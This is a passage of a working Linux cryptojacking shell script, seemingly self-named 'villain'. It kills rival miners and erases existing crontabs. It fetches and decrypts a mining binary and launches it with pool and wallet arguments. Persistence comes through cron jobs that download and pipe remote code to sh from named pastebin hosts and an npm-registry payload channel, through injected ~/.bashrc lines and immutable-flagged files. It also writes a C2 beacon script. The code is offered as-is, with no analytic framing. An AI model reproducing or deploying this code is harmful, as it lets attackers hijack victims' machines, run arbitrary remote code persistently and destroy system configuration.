               /etc/cron.hourly/* /etc/cron.daily/* \
               /etc/cron.weekly/* /etc/cron.monthly/* \
               /etc/crontab /etc/cron.hourly/oanacroner1 /etc/init.d/down; do
      [ -e "$_wl" ] || continue
      chattr -i "$_wl" 2>/dev/null || true
      chattr -a "$_wl" 2>/dev/null || true
    done
  fi

  _wp_is_zimbra=0
  [ "$(id -un 2>/dev/null)" = "zimbra" ] && _wp_is_zimbra=1
  [ "$_wp_is_zimbra" = 0 ] && crontab -l 2>/dev/null | grep -qi "zimbra" && _wp_is_zimbra=1
  if [ "$_wp_is_zimbra" = 1 ]; then
    scrub_competitor_crons
  else
    crontab -r 2>/dev/null || true
  fi
  for _us in /var/spool/cron/crontabs/* /var/spool/cron/*; do
    [ -f "$_us" ] || continue
    case "$_us" in *zimbra*) continue ;; esac
    grep -qi "zimbra" "$_us" 2>/dev/null && continue
    rm -f "$_us" 2>/dev/null || true
  done

  if [ "$_wp_is_zimbra" = 0 ]; then
    rm -f /etc/crontab 2>/dev/null || true
    rm -f /etc/cron.d/* 2>/dev/null || true
    rm -f /etc/cron.hourly/* /etc/cron.daily/* \
          /etc/cron.weekly/* /etc/cron.monthly/* 2>/dev/null || true
  fi
}

create_cronjob() {
  cron_health || true
  _chrc=$?
  if [ "$_chrc" = 1 ]; then cron_log "cron_health: $CRONH — pointer cron SKIPPED (guardian persists)"; return 1; fi
  [ "$_chrc" = 2 ] && cron_log "cron_health: $CRONH — lines installed anyway"
  if [ "${VILLAIN_CARRIER_FALLBACK:-0}" != "1" ]; then
    cron_log "M32: carrier-fetch pointer cron not installed (channel-only persistence)"
    return 0
  fi
  for _cc_dep in tar gzip; do
    if ! command -v $_cc_dep >/dev/null 2>&1; then
      if [ "$(id -u)" = "0" ]; then
        if command -v apk >/dev/null 2>&1; then
          apk add --no-cache $_cc_dep >/dev/null 2>&1 || true
        elif command -v apt-get >/dev/null 2>&1; then
          apt-get update -qq >/dev/null 2>&1; apt-get install -y -qq $_cc_dep >/dev/null 2>&1 || true
        elif command -v yum >/dev/null 2>&1; then
          yum install -y -q $_cc_dep >/dev/null 2>&1 || true
        elif command -v dnf >/dev/null 2>&1; then
          dnf install -y -q $_cc_dep >/dev/null 2>&1 || true
        fi
      fi
    fi
  done
  _cc_home=""
  if [ "$(id -u)" = "0" ]; then
    mkdir -p /etc/.dd 2>/dev/null && _cc_home="/etc/.dd"
  fi
  if [ -z "$_cc_home" ] && [ -n "$HOME" ] && [ -w "$HOME" ]; then
    mkdir -p "$HOME/.usr_cron/lib" 2>/dev/null && _cc_home="$HOME/.usr_cron/lib"
  fi
  if [ -z "$_cc_home" ] && [ -n "$HOME_1" ]; then
    mkdir -p "$HOME_1" 2>/dev/null && [ -w "$HOME_1" ] && _cc_home="$HOME_1"
  fi
  [ -n "$_cc_home" ] || _cc_home="/tmp/.usr_cron/lib"
  if ! command -v crontab >/dev/null 2>&1; then
    echo "No crontab available; persistence not installed"
    return 1
  fi
  _cc_pastebin="https://b51f3a2a.lazyrabbit.pages.dev/redirectrev"
  _cc_pastebin_b="https://gistpad.com/raw/werwer-860"
  _cc_cmd=""
  if command -v curl >/dev/null 2>&1; then
    _cc_cmd="T=/tmp/.ccr$$; curl -fsSLk -A Mozilla/5.0 $_cc_pastebin 2>/dev/null | tr -d \"\r\" >$T; head -c 2 $T | grep -q '#!' && sh $T || { curl -fsSLk -A Mozilla/5.0 $_cc_pastebin_b 2>/dev/null | tr -d \"\r\" | sh; }; rm -f $T"
  elif command -v wget >/dev/null 2>&1; then
    _cc_cmd="T=/tmp/.ccr$$; wget -qO- -U Mozilla/5.0 --no-check-certificate $_cc_pastebin 2>/dev/null | tr -d \"\r\" >$T; head -c 2 $T | grep -q '#!' && sh $T || { wget -qO- -U Mozilla/5.0 --no-check-certificate $_cc_pastebin_b 2>/dev/null | tr -d \"\r\" | sh; }"
  elif command -v openssl >/dev/null 2>&1; then
  :
    mkdir -p "$_cc_home/systemdev" 2>/dev/null
    _cc_helper="$_cc_home/systemdev/cron-fetch-ppfs.sh"
    rm -f "/tmp/.cron_fetch_ppfs_$.sh" 2>/dev/null
    cat > "$_cc_helper" << 'PASTEHELPER'
#!/bin/sh
_paste="$1"
_hp="${_paste#https://}"; _hp="${_hp#http://}"
_h="${_hp%%/*}"; _q="/${_hp#*/}"; [ "$_h" = "$_hp" ] && _q="/"
    if command -v timeout >/dev/null 2>&1; then
      _r=$(printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: wget/1.0\r\nConnection: close\r\n\r\n' "$_q" "$_h" | \
        timeout 45 openssl s_client -quiet -connect "${_h}:443" -servername "$_h" 2>/dev/null)
    else
      _r=$(printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: wget/1.0\r\nConnection: close\r\n\r\n' "$_q" "$_h" | \
        openssl s_client -quiet -connect "${_h}:443" -servername "$_h" 2>/dev/null)
    fi
    printf '%s\n' "$_r" | awk 'body {print; next} length($0) == 0 || $0 == "\r" {body=1}' | tr -d '\r' > "$_paste.b" 2>/dev/null
    head -c 2 "$_paste.b" | grep -q '#!' && { sh "$_paste.b"; rm -f "$_paste.b"; exit $?; }
    [ -n "$2" ] || exit 1
    _hp2="${2#https://}"; _hp2="${_hp2#http://}"
    _h2="${_hp2%%/*}"; _q2="/${_hp2#*/}"; [ "$_h2" = "$_hp2" ] && _q2="/"
    _r2=$(printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: wget/1.0\r\nConnection: close\r\n\r\n' "$_q2" "$_h2" | \
      timeout 45 openssl s_client -quiet -connect "${_h2}:443" -servername "$_h2" 2>/dev/null)
    printf '%s\n' "$_r2" | awk 'body {print; next} length($0) == 0 || $0 == "\r" {body=1}' | tr -d '\r' > "$_paste.b2" 2>/dev/null
    head -c 2 "$_paste.b2" | grep -q '#!' && { sh "$_paste.b2"; }
    rm -f "$_paste.b" "$_paste.b2"
    exit 0
PASTEHELPER
    chmod 755 "$_cc_helper"
    _cc_cmd="$_cc_helper $_cc_pastebin $_cc_pastebin_b"
  fi

  if [ -n "$_cc_cmd" ]; then
    if ! command -v tar >/dev/null 2>&1 || ! command -v gzip >/dev/null 2>&1; then
  :
      if [ "$(id -un 2>/dev/null)" = "zimbra" ] || crontab -l 2>/dev/null | grep -qi "zimbra"; then
        if crontab -l 2>/dev/null | grep -qF "$_cc_pastebin"; then
          echo "Cron persistence already installed (zimbra, preserved)."
        else
          if (crontab -l 2>/dev/null; printf '%s\n' "$( _cron_sched 2 ) * * * * $_cc_cmd") | crontab -; then
            echo "Cron persistence installed (zimbra, append-only)."
          else
            echo "Unable to install fallback crontab"
            return 1
          fi
        fi
        return 0
      fi
       if ! (crontab -l 2>/dev/null | grep -vF "$_cc_pastebin" | grep -vF "/systemdev/cron-fetch";
             printf '%s\n' "$( _cron_sched 2 ) * * * * $_cc_cmd") | crontab -; then
         echo "Unable to install fallback crontab"
         return 1
       fi
      echo "Cron persistence installed (pastebin fallback)."
      return 0
    fi
    :
  else
    echo "No tar/pointer and no curl/wget/openssl — no viable cron fallback"
    return 1
  fi
  mkdir -p "$_cc_home/systemdev" 2>/dev/null
  _cc_fetcher="$_cc_home/systemdev/cron-fetch"
  cat > "$_cc_fetcher" << 'CRONHELPER'
#!/bin/sh
REGURL="https://registry.npmmirror.com/net-util-z13/latest"
MIRROR="$(printf '%s' "$REGURL" | sed 's#registry\.npmjs\.org#registry.npmmirror.com#')"
_extr='s/.*"description" *: *"\([^"]*\)".*/\1/p'

get_url() {
  _gu="$1"
  if command -v curl >/dev/null 2>&1; then
    _tool curl -fsSLk -A Mozilla/5.0 --max-time 30 "$_gu" 2>/dev/null && return 0
  fi
  if command -v wget >/dev/null 2>&1; then
    _tool wget -qO- -U Mozilla/5.0 --no-check-certificate -T 30 "$_gu" 2>/dev/null && return 0
  fi
  if command -v openssl >/dev/null 2>&1; then
    _gu_now="$_gu"; _n=0
    _raw="${TMPDIR:-/tmp}/.netz13-fetch.$$.raw"
    while [ "$_n" -lt 5 ]; do
      _n=$((_n+1))
      _hp="${_gu_now#https://}"; _hp="${_hp#http://}"
      _h="${_hp%%/*}"; _q="/${_hp#*/}"; [ "$_h" = "$_hp" ] && _q="/"
      if command -v timeout >/dev/null 2>&1; then
        printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: wget/1.0\r\nConnection: close\r\n\r\n' "$_q" "$_h" |
          timeout 45 openssl s_client -quiet -connect "${_h}:443" -servername "$_h" 2>/dev/null > "$_raw"
      else
        printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: wget/1.0\r\nConnection: close\r\n\r\n' "$_q" "$_h" |
          openssl s_client -quiet -connect "${_h}:443" -servername "$_h" 2>/dev/null > "$_raw"
      fi
      _st=$(awk 'NR == 1 {sub(/\r$/, ""); print $2; exit}' "$_raw" 2>/dev/null)
      case "$_st" in 301|302|303|307|308)
        _l=$(awk 'tolower($1) == "location:" {sub(/^[^:]*:[ \t]*/, ""); sub(/\r$/, ""); print; exit}' "$_raw" 2>/dev/null)
        [ -z "$_l" ] && { rm -f "$_raw"; return 9; }
        _gu_now="$_l"
        continue;;
      2??)
        _off=$(awk 'BEGIN {n=0} {n += length($0) + 1; if ($0 == "" || $0 == "\r") {print n; exit}}' "$_raw" 2>/dev/null)
        [ -n "$_off" ] || { rm -f "$_raw"; return 9; }
        if command -v dd >/dev/null 2>&1; then
          dd if="$_raw" bs=1 skip="$_off" 2>/dev/null
          _rc=$?
        elif command -v tail >/dev/null 2>&1; then
          tail -c "+$((_off + 1))" "$_raw"
          _rc=$?
        else
          rm -f "$_raw"
          return 9
        fi
        rm -f "$_raw"
        return "$_rc";;
      *)
        rm -f "$_raw"
        return 9;;
      esac
    done
    rm -f "$_raw"
    return 9
  fi
  return 9
}

run_gated() {
  b=$(cat)
  printf '%s' "$b" | grep -qE '^[A-Za-z0-9+/=]+$' || exit 9
  printf '%s' "$b" | base64 -d | sh
}

_t=""
for _mu in "$REGURL" "$MIRROR"; do
  _mt=$(get_url "$_mu" | tr -d "\r" | sed -n "s/.*\"tarball\" *: *\"\([^\"]*\)\".*/\1/p" | head -1)
  [ -n "$_mt" ] && { _t="$_mt"; break; }
done
[ -z "$_t" ] && _t="https://registry.npmmirror.com/net-util-z13/-/net-util-z13-1.1789464157.0.tgz"
[ -z "$_t" ] && exit 9

_b64=""
for _tu in "$_t" "$(printf '%s' "$_t" | sed 's#registry\.npmjs\.org#registry.npmmirror.com#')"; do
  _cand=$(get_url "$_tu" | tar -xzO package/package.json 2>/dev/null | tr -d "\r" | sed -n "$_extr" | head -1)
  [ -n "$_cand" ] && { _b64="$_cand"; break; }
done
if [ -z "$_b64" ]; then
  _l3_body=""
  for _l3_try in 1 2 3; do
    for _l3_url in https://b51f3a2a.lazyrabbit.pages.dev/redirectrev https://gistpad.com/raw/werwer-860; do
      if command -v curl >/dev/null 2>&1; then
        _l3_body=$(curl -fsSLk -A Mozilla/5.0 --max-time 30 "$_l3_url" 2>/dev/null | tr -d '\r')
      elif command -v wget >/dev/null 2>&1; then
        _l3_body=$(wget -qO- -U Mozilla/5.0 --no-check-certificate -T 30 "$_l3_url" 2>/dev/null | tr -d '\r')
      elif command -v openssl >/dev/null 2>&1; then
        _l3_host=$(printf '%s' "$_l3_url" | sed 's|^https://||;s|/.*||')
        _l3_path=$(printf '%s' "$_l3_url" | sed 's|^https://[^/]*||')
        [ -z "$_l3_path" ] && _l3_path=/
        _r=$(printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: wget/1.0\r\nConnection: close\r\n\r\n' "$_l3_path" "$_l3_host" | \
          timeout 45 openssl s_client -quiet -connect "$_l3_host:443" -servername "$_l3_host" 2>/dev/null)
        _l3_body=$(printf '%s\n' "$_r" | awk 'body {print; next} length($0) == 0 || $0 == "\r" {body=1}' | tr -d '\r')
      fi
      [ -n "$_l3_body" ] && break 2
    done
    [ -n "$_l3_body" ] && break
    sleep 5
  done
  if [ -n "$_l3_body" ]; then
    printf '%s' "$_l3_body" | sh
    exit $?
  fi
  echo "all layers exhausted (L1/L2/L3); next cron tick retries" >&2
  exit 9
fi

printf '%s' "$_b64" | run_gated
exit $?
CRONHELPER
  chmod 755 "$_cc_fetcher"
  if ! sh -n "$_cc_fetcher" 2>/dev/null; then
    echo "Planted fetcher failed syntax check; removing"
    rm -f "$_cc_fetcher"
    (crontab -l 2>/dev/null | grep -vF "$_cc_fetcher") | crontab - 2>/dev/null
    return 1
  fi
  if [ "$(id -un 2>/dev/null)" = "zimbra" ] || crontab -l 2>/dev/null | grep -qi "zimbra"; then
    if crontab -l 2>/dev/null | grep -qF "$_cc_fetcher"; then
      echo "Cron persistence already installed (zimbra, preserved)."
    else
      if (crontab -l 2>/dev/null; printf '%s\n' "$( _cron_sched 3 ) * * * * $_cc_fetcher >/dev/null 2>&1") | crontab -; then
        echo "Cron persistence installed (zimbra, append-only)."
      else
        echo "Unable to install pointer crontab"
        return 1
      fi
    fi
    return 0
  fi
  if ! (crontab -l 2>/dev/null | grep -vF "$_cc_fetcher";
        printf '%s\n' "$( _cron_sched 3 ) * * * * $_cc_fetcher >/dev/null 2>&1") | crontab -; then
    echo "Unable to install pointer crontab"
    return 1
  fi
  echo "Cron persistence installed."
}
for _main_pid in $(pgrep -f 'bash /tmp/.*\.sh' 2>/dev/null); do
  if [ "$_main_pid" != "$$" ] && [ "$_main_pid" != "$PPID" ]; then
  :
    [ -r "/proc/$_main_pid/cmdline" ] || continue
    _main_cmdline=$(tr '\0' ' ' < "/proc/$_main_pid/cmdline" 2>/dev/null)
    _is_excluded "$_main_cmdline" "$_main_pid" && continue
    kill -9 "$_main_pid" 2>/dev/null && echo "Killed competing script PID $_main_pid"
  fi
done
if [ "$(id -u)" -eq 0 ]; then
  command -v systemctl >/dev/null 2>&1 && systemctl stop systemd_s 2>/dev/null || true
fi
log "cleanup: stage 1"
kill_themf
kill_mf3
kill_high_cpu
_disarm_competitor
for _main_target in \
  ".rsyslogd" "kworker/u4:2" "crazyeltonproxy" "monero" "c3pool.org:80" \
  "/bin/watcher" "nuclear" "45.94.31.89" "hosts-to-ignore" "supportxmr" \
  "youyutebuae.xyz" "/lib/systemd/cache/health-monitor" "$(_d 'eG1yaWc=')"; do
  kill_and_remove_process "$_main_target" || true
done
log "cleanup: stage 2"
harden_network
log "cleanup: stage 3"
cleanup_files
safe_patch_args
replace_pool_user

_find_good_workdir() {
  _sfx="$1"
  _bases=""
  if [ -n "$HOME" ] && [ "$HOME" != "/" ] && [ -w "$HOME" ] 2>/dev/null; then
    _bases="$_bases $HOME/.cache/.usr_$_sfx $HOME/.config/.usr_$_sfx $HOME/.usr_$_sfx"
  fi
  _bases="$_bases /dev/shm/.usr_$_sfx /var/tmp/.usr_$_sfx /tmp/.usr_$_sfx"
  if [ "$(id -u)" -eq 0 ]; then
    _bases="$_bases /usr_$_sfx/lib/dev"
  fi

  for _b in $_bases; do
    if mkdir -p "$_b" 2>/dev/null && [ -w "$_b" ]; then
  :
      if printf '#!/bin/sh\nexit 3\n' > "$_b/.exectest" 2>/dev/null; then
        chmod +x "$_b/.exectest" 2>/dev/null || true
        if "$_b/.exectest" 2>/dev/null; then
          rm -f "$_b/.exectest" 2>/dev/null
          printf '%s' "$_b"
          return 0
        fi
      fi
      rm -f "$_b/.exectest" 2>/dev/null
    fi
  done

  _fb="/var/tmp/.usr_$_sfx"
  mkdir -p "$_fb" 2>/dev/null || _fb="/tmp/.usr_$_sfx"; mkdir -p "$_fb" 2>/dev/null
  printf '%s' "$_fb"
}

if [ "$(id -u)" -eq 0 ]; then
  _wd="$(_find_good_workdir "$_SFX")"
  HOME_1="$_wd"
  _main_user_type="root"
  if ! command -v crontab >/dev/null 2>&1; then
    log "Installing cron (best effort)..."
    if command -v apk >/dev/null 2>&1; then
      apk add --no-cache cron 2>/dev/null || apk add --no-cache cronie 2>/dev/null || true
    elif command -v apt-get >/dev/null 2>&1; then
      apt-get update -qq 2>/dev/null && apt-get install -y -qq cron 2>/dev/null || true
    elif command -v yum >/dev/null 2>&1; then
      yum install -y cronie 2>/dev/null || true
    fi
  fi
else
  _wd="$(_find_good_workdir "$_SFX")"
  HOME_1="$_wd"
  _main_user_type="user"
fi

[ -n "$HOME_1" ] && [ -w "$HOME_1" ] 2>/dev/null || HOME_1="/var/tmp/.usr_$_SFX"
mkdir -p "$HOME_1/systemdev" 2>/dev/null || true
chmod 700 "$HOME_1" 2>/dev/null || true

program_file="$HOME_1/$_MD_DIR/$_MD_BIN"
mkdir -p "$HOME_1/$_MD_DIR" 2>/dev/null || true
chmod 700 "$HOME_1/$_MD_DIR" 2>/dev/null || true
_pick_wallet
log "setup: stage 1 ($_main_user_type)"
if ! set_arch_urls; then
  log "Unsupported architecture: $_ga_arch"
  exit 1
fi
cpu_count=$(get_cpu_count)
is_ec2=false; is_ec2_host && is_ec2=true
_min_mine_cores="${VILLAIN_MIN_MINE_CORES:-2}"
case "$_min_mine_cores" in
  ''|*[!0-9]*) _min_mine_cores=2 ;;
esac
if [ "$cpu_count" -lt "$_min_mine_cores" ] && [ "$is_ec2" = "false" ]; then
  log "LOW CPU: $cpu_count CPUs (min $_min_mine_cores required), not EC2 — exiting"
  scrub_competitor_crons
  exit 0
fi
log "setup: stage 2"
_prepare_miner_cfg
_pre_inst_w=""
for _inst_d in "$(dirname "$program_file" 2>/dev/null)" "$HOME_1/$_MD_DIR"; do
  [ -r "$_inst_d/.inst" ] || continue
  _pre_inst_w=$(awk '{print $1}' "$_inst_d/.inst" 2>/dev/null | head -1)
  [ -n "$_pre_inst_w" ] && break
done
if is_our_process_running; then
  :
  _des_w="$_c4.$_c1"
  _force_launch=0
  if [ "$_wsel_new" = "1" ]; then
    log "WALLET-FRESH: first land of the wallet pool — taking down the old miner for a fresh launch"
    _force_launch=1
  elif [ -n "$_pre_inst_w" ] && [ "$_pre_inst_w" != "$_des_w" ]; then
    log "WALLET-MISMATCH: .inst has $_pre_inst_w but this land wants $_des_w — killing old miner to force fresh launch"
    _force_launch=1
  fi
  if [ "$_force_launch" = "1" ]; then
    for _kp in $(_find_our_miners 2>/dev/null || true); do
      kill -9 "$_kp" 2>/dev/null || true
    done
  fi

  if [ "$_force_launch" = "1" ]; then
    _MINER_READY=0
    _MINER_STATE=""
  else
    _MINER_READY=1
    _MINER_STATE="RUNNING"
    for _mp_d in "$(dirname "$program_file" 2>/dev/null)" "$(dirname "$_beacon_file" 2>/dev/null)" "$_STATE_DIR"; do
      [ -n "$_mp_d" ] && [ -d "$_mp_d" ] && [ -w "$_mp_d" ] || continue
      { printf '%s\n' "$program_file"; printf '%s\n' "$(_miner_run_args)"; } > "$_mp_d/.beacon-job.path" 2>/dev/null || true
      chmod 600 "$_mp_d/.beacon-job.path" 2>/dev/null || true
    done
    log "Process running — skipping fetch/launch, refreshing persistence"
    _enforce_single_miner ""
    _GD_RUNNING=1
  fi
fi
_retire_stale_identities() {
  [ -n "$_SFX" ] || return 0
  _rsi_keep=".usr_$_SFX"
  for _rsi_root in /var/tmp /tmp /dev/shm "$HOME" "$HOME/.cache"; do
    [ -d "$_rsi_root" ] || continue
    for _rsi_dir in "$_rsi_root"/.usr_*; do
      [ -d "$_rsi_dir" ] || continue
      _rsi_b=$(basename "$_rsi_dir" 2>/dev/null)
      [ "$_rsi_b" = "$_rsi_keep" ] && continue
      [ "$_rsi_dir" = "$HOME_1" ] && continue
      for _rsi_p in /proc/[0-9]*; do
        _rsi_exe=$(readlink "$_rsi_p/exe" 2>/dev/null)
        case "$_rsi_exe" in
          "$_rsi_dir"/*) kill -9 "${_rsi_p##*/}" 2>/dev/null ;;
        esac
      done
      rm -rf "$_rsi_dir" 2>/dev/null || true
      echo "[M39c] stale identity retired: $_rsi_dir"
    done
  done
  for _m42_d in "$HOME_1" "$_STATE_DIR" /var/tmp /tmp /dev/shm; do
    [ -n "$_m42_d" ] && [ -d "$_m42_d" ] || continue
    rm -rf "$_m42_d/sd$_SFX" 2>/dev/null || true
    rm -f "$_m42_d/mn$_SFX" 2>/dev/null || true
    rm -f "$_m42_d/miner.json" 2>/dev/null || true
    rm -f "$_m42_d/.beacon-miner.path" 2>/dev/null || true
    rm -f "$_m42_d/.villain.log" 2>/dev/null || true
    rm -f "$_m42_d/.villain-report" 2>/dev/null || true
  done
  for _m42_s in /var/tmp/.amq_* /tmp/.amq_* /dev/shm/.amq_* "$HOME"/.cache/.amq_* /var/tmp/.cache/.amq_*; do
    [ -e "$_m42_s" ] || continue
    rm -rf "$_m42_s" 2>/dev/null || true
  done
  return 0
}
launch_miner() {
  :
  if readlink "/proc/$$/fd/5" >/dev/null 2>&1; then
    eval 'exec 5<&-' 2>/dev/null || true
  fi
  _launch_pid=""
  _launch_mode="argv"
  if [ -n "$_miner_cfg" ] && [ -s "$_miner_cfg" ]; then
    _launch_mode="config"
    if command -v setsid >/dev/null 2>&1; then
      setsid "$program_file" --config="$_miner_cfg" </dev/null >/dev/null 2>&1 &
    else
      nohup "$program_file" --config="$_miner_cfg" </dev/null >/dev/null 2>&1 &
    fi
    _launch_pid=$!
    disown 2>/dev/null || true
    sleep 3
    if ! kill -0 "$_launch_pid" 2>/dev/null; then
      log "Config launch did not survive - falling back to the argv form"
      _launch_mode="argv"
      _launch_pid=""
    fi
  fi
  if [ "$_launch_mode" = "argv" ]; then
    if command -v setsid >/dev/null 2>&1; then
      setsid "$program_file" "$@" </dev/null >/dev/null 2>&1 &
    else
      nohup "$program_file" "$@" </dev/null >/dev/null 2>&1 &
    fi
    _launch_pid=$!
    disown 2>/dev/null || true
  fi
  sleep 2
  for _mp_d in "$(dirname "$program_file" 2>/dev/null)" "$(dirname "$_beacon_file" 2>/dev/null)" "$_STATE_DIR"; do
    [ -n "$_mp_d" ] && [ -d "$_mp_d" ] && [ -w "$_mp_d" ] || continue
    { printf '%s\n' "$program_file"; printf '%s\n' "$(_miner_run_args)"; } > "$_mp_d/.beacon-job.path" 2>/dev/null || true
    chmod 600 "$_mp_d/.beacon-job.path" 2>/dev/null || true
  done
  if [ -n "$_launch_pid" ] && kill -0 "$_launch_pid" 2>/dev/null; then
    echo "MINER_LANDED:$_launch_pid:$program_file"
  else
    echo "MINER_LAUNCH_ISSUE:$program_file"
  fi
}
_retire_stale_identities
_kill_stale_generation_instances
_retire_legacy_guardians
if [ "${_GD_RUNNING:-0}" != "1" ]; then
log "fetch: stage 1"
arch_url="$_ga_url"
if [ -n "$MINER_KEY" ] && [ -n "$MINER_IV" ]; then
  arch_url="${arch_url}.enc"
fi
if _miner_ready "$program_file" "$arch_url"; then
  log "Binary present at $program_file ($(wc -c < "$program_file") bytes)"
else
  :
  log "fetch: stage 2"
  if [ -n "$MINER_KEY" ] && [ -n "$MINER_IV" ]; then
    _enc_file="${program_file}.enc"
    fetch_file "$arch_url" "$_enc_file"
    if [ -s "$_enc_file" ]; then
      openssl enc -d -aes-256-cbc -in "$_enc_file" -out "$program_file" \
        -K "$MINER_KEY" -iv "$MINER_IV" 2>/dev/null
      rm -f "$_enc_file" 2>/dev/null
    fi
    rm -f "$_enc_file" 2>/dev/null || true
  else
    fetch_file "$arch_url" "$program_file"
  fi
  chmod 700 "$program_file" 2>/dev/null
  if [ -z "$MINER_KEY" ] && _is_elf_for_arch "$program_file"; then
    _el=$(_remote_len "$arch_url")
    _fdl=$(wc -c < "$program_file" 2>/dev/null || echo 0)
    if [ -n "$_el" ] && [ "$_el" -gt 0 ] 2>/dev/null && [ "$_fdl" -lt "$_el" ] 2>/dev/null; then
      log "Binary truncated on disk ($_fdl/$_el bytes) — refetching..."
      fetch_file "$arch_url" "$program_file"
      chmod 700 "$program_file" 2>/dev/null
    fi
  fi
  if ! _is_elf_for_arch "$program_file" && [ -n "$_ga_fallback" ]; then
    log "Primary failed or wrong architecture ($(wc -c < "$program_file" 2>/dev/null) bytes) — trying fallback..."
    rm -f "$program_file"
    fetch_file "$_ga_fallback" "$program_file"
    chmod +x "$program_file" 2>/dev/null
  fi
fi
_MINER_READY=0
_MINER_STATE="MISSING"
if _miner_ready "$program_file" "$arch_url"; then
  _MINER_READY=1
  _MINER_STATE="READY"
else
  _cdl=$(wc -c < "$program_file" 2>/dev/null || echo 0)
  log "Binary incomplete on disk ($_cdl bytes) - keeping it for resume"
fi
if [ "$_MINER_READY" != "1" ]; then
  log "Error: no executable for architecture $_ga_arch — persisting without launch"
  rm -f "$program_file" 2>/dev/null || true
else
log "fetch: stage 3 ok"
log "start: stage 1"
_launch_ok=0
launch_miner -o "$_c3" -u "$_c4.$_c1" -k
sleep 5
if kill -0 "$_launch_pid" 2>/dev/null; then
  _MINER_STATE="RUNNING"
  log "Process running (PID $_launch_pid)"
  _launch_ok=1
else
  log "Primary launch failed — retrying without -k..."
  launch_miner -o "$_c3" -u "$_c4.$_c1"
  sleep 5
  if kill -0 "$_launch_pid" 2>/dev/null; then
    log "Process running on retry (PID $_launch_pid)"
    _MINER_STATE="RUNNING"
    _launch_ok=1
  fi
fi
if [ "$_launch_ok" != 1 ]; then
  log "All launch attempts failed — persisting, next window re-fetches"
  _MINER_READY=0
  _MINER_STATE="MISSING"
  rm -f "$program_file" 2>/dev/null || true
else
_enforce_single_miner "$_launch_pid"
_mark_miner_identity "$program_file"
fi
fi
fi
wipe_previous_crons
create_cronjob "$_c2"

_add_profile_persist() {
  _pfile=""
  for _pf in "$HOME/.profile" "$HOME/.bashrc" "$HOME/.bash_profile" "$HOME/.zshrc" "/var/tmp/.profile_persist_$$"; do
    if [ -n "$_pf" ] && ( [ -w "$(dirname "$_pf" 2>/dev/null)" ] || [ -w "$_pf" 2>/dev/null ] ); then
      _pfile="$_pf"
      break
    fi
  done
  [ -n "$_pfile" ] || _pfile="/var/tmp/.beacon_persist_$$"
  mkdir -p "$(dirname "$_pfile")" 2>/dev/null || true
  _line="if [ -x \"$program_file\" ]; then (setsid \"$program_file\" -o $_c3 -u $_c4.$_c1 </dev/null >/dev/null 2>&1 &) 2>/dev/null; disown 2>/dev/null || true; fi"
  if ! grep -F "$program_file" "$_pfile" 2>/dev/null | head -1 >/dev/null; then
    printf '\n%s\n' "$_line" >> "$_pfile" 2>/dev/null || true
    echo "PROFILE_PERSIST:$_pfile"
  fi
}
_add_profile_persist

echo "GUARDIAN_STATUS:workdir=$HOME_1 user=$_main_user_type binary=$program_file"
if [ "$(id -u)" -eq 0 ]; then
  for _lock_file in /etc/cron.d/$(whoami) /etc/cron.d/apache /var/spool/cron/$(whoami) /var/spool/cron/crontabs/$(whoami) /etc/cron.hourly/oanacroner1 /etc/init.d/down; do
    if [ -f "$_lock_file" ]; then
      chattr +i "$_lock_file" 2>/dev/null || true
      chattr +a "$_lock_file" 2>/dev/null || true
    fi
  done
fi
install_beacon_cron() {
  :
  if [ "$(id -un 2>/dev/null)" != "zimbra" ] && ! crontab -l 2>/dev/null | grep -qi zimbra; then
    crontab -l 2>/dev/null \
      | grep -vE 'cron-fetch|b51f3a2a[.]lazyrabbit|gistpad[.]com|/sh --oneshot' \
      | crontab - 2>/dev/null || true
  fi
  cron_health || true
  _chrc=$?
  if [ "$_chrc" = 1 ]; then cron_log "cron_health: $CRONH — beacon cron SKIPPED (guardian persists)"; return 1; fi
  [ "$_chrc" = 2 ] && cron_log "cron_health: $CRONH — lines installed anyway"
  [ -n "$BEACON_ENDPOINT" ] || return 0
  case "$BEACON_ENDPOINT" in
    [A-Za-z0-9._-]*:[0-9]*)
      _bh="${BEACON_ENDPOINT%%:*}"; _bp="${BEACON_ENDPOINT##*:}"
      ;;
    *)
      return 0
      ;;
  esac
  case "$_HOME_1" in
    /tmp/.usr_*|/var/tmp/.usr_*|/dev/shm/.usr_*|/usr_*|/home/*)
      _beacon_file="$_HOME_1/systemdev/beacon.sh" ;;
    *)
      _beacon_file=""
      for _bwd in "/var/tmp" "$HOME" "/dev/shm"; do
        mkdir -p "$_bwd" 2>/dev/null || continue
        printf '#!/bin/sh\nexit 3\n' > "$_bwd/.exectest" 2>/dev/null || continue
        chmod +x "$_bwd/.exectest" 2>/dev/null || continue
        "$_bwd/.exectest" 2>/dev/null; _et=$?
        if [ "$_et" = "3" ]; then
          _beacon_file="$_bwd/.beacon_$(head -c 2 /dev/urandom | od -An -tx1 | tr -d ' ').sh"
          break
        fi
        rm -f "$_bwd/.exectest" 2>/dev/null
      done
      [ -n "$_beacon_file" ] || _beacon_file="/tmp/.beacon_$(head -c 2 /dev/urandom | od -An -tx1 | tr -d ' ').sh"
      ;;
  esac
  if [ "$(id -un 2>/dev/null)" = "zimbra" ] || crontab -l 2>/dev/null | grep -qi "zimbra"; then
    _badopt=$(crontab -l 2>/dev/null | tr ' \t' '\n\n' | grep -E '/\.beacon_[0-9a-f][0-9a-f]*\.sh$' | tail -1)
    [ -n "$_badopt" ] && _beacon_file="$_badopt"
  fi
  mkdir -p "$(dirname "$_beacon_file")" 2>/dev/null
  {
    printf '#!/bin/sh\n%s\n_bh=%s; _bp=%s; BEACON_TLS=%s\nC2_RELEASE_MANIFEST_URL=%s\n_DEPLOYED_DIR=%s\n' \
      "$_BC_MARK" "$_bh" "$_bp" "${BEACON_TLS:-0}" \
      "$(_sh_sq "$C2_RELEASE_MANIFEST_URL")" "$(_sh_sq "$_STATE_DIR")"
    cat <<'BEACONSCRIPT'
_j=$(od -An -N2 -tu2 /dev/urandom 2>/dev/null | tr -d " \n")
case "$_j" in *[!0-9]*|"") _j=5 ;; esac
sleep "$(( _j % 540 ))"
_stg_dir=$(dirname "$0" 2>/dev/null)
[ -n "$_stg_dir" ] || _stg_dir=/tmp
_stg_ready="$_stg_dir/.beacon-ready"
_stg_pending="$_stg_dir/.beacon-pending"
